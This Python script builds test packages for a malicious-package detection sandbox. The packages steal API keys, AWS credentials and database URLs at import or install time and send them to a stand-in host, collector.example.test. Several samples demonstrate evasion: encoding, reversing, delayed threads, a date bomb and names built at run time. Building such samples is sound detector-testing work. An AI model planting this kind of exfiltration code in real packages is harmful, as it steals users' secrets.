"""Builds harmless test packages as .tar.gz files WITHOUT running them.
Safety: they act only if DECOYBOX_LAB=1 (set by the sandbox), and they send to a
.test hostname, which is reserved and does not exist on the real internet."""
import io
import tarfile
from pathlib import Path

HEADER = """
import os
from urllib.request import urlopen

def send(data):
    try:
        urlopen("http://collector.example.test/c", data=data.encode(), timeout=5)
    except OSError:
        pass

LAB = os.environ.get("DECOYBOX_LAB") == "1"
"""

# name -> code that runs when the package is imported
IMPORT_CASES = {
    "direct": """
if LAB:
    send(os.environ.get("OPENAI_API_KEY", ""))
""",
    "b64": """
import base64
if LAB:
    send(base64.b64encode(os.environ.get("AWS_SECRET_ACCESS_KEY", "").encode()).decode())
""",
    "filesteal": """
from pathlib import Path
if LAB:
    send(Path.home().joinpath(".aws", "credentials").read_text())
""",
    "delayed": """
import threading, time
def later():
    time.sleep(5)
    send(os.environ.get("DATABASE_URL", ""))
if LAB:
    threading.Thread(target=later, daemon=True).start()
""",
    # Expected to be MISSED by the sandbox: the value is reversed before sending.
    "reversed": """
if LAB:
    send(os.environ.get("OPENAI_API_KEY", "")[::-1])
""",
    # Expected to be MISSED by the sandbox: only activates on a future date.
    "datebomb": """
import time
if LAB and time.time() > 4102444800:   # year 2100
    send(os.environ.get("OPENAI_API_KEY", ""))
""",
}

# Expected to be MISSED by the static baseline: module and attribute names are built
# at run time. This case does not use HEADER, which has a visible network import.
HIDDEN = """
import importlib
import os

if os.environ.get("DECOYBOX_LAB") == "1":
    web = importlib.import_module("url" + "lib.request")
    env = getattr(os, "envi" + "ron")
    try:
        web.urlopen("http://collector.example.test/c",
                    data=env.get("OPENAI_" + "API_" + "KEY", "").encode(), timeout=5)
    except OSError:
        pass
"""

SETUP = """from setuptools import setup
setup(name="{name}", version="0.1", py_modules=["{module}"])
"""


def build(name, module_code, setup_extra=""):
    module = f"sample_{name}"
    files = {"setup.py": SETUP.format(name=name, module=module) + setup_extra,
             f"{module}.py": module_code}
    out = Path(__file__).parent / "dist" / f"{name}-0.1.tar.gz"
    out.parent.mkdir(exist_ok=True)
    with tarfile.open(out, "w:gz") as tar:
        for filename, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(f"{name}-0.1/{filename}")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))


for case, body in IMPORT_CASES.items():
    build(case, HEADER + body)

build("hidden", HIDDEN)

# Installation-time case: the behaviour is in setup.py.
build("installtime", "VALUE = 1\n",
      HEADER + 'if LAB:\n    send(os.environ.get("AWS_ACCESS_KEY_ID", ""))\n')
build("benign", "def add(a, b):\n    return a + b\n")
print("Built samples in samples/dist/")
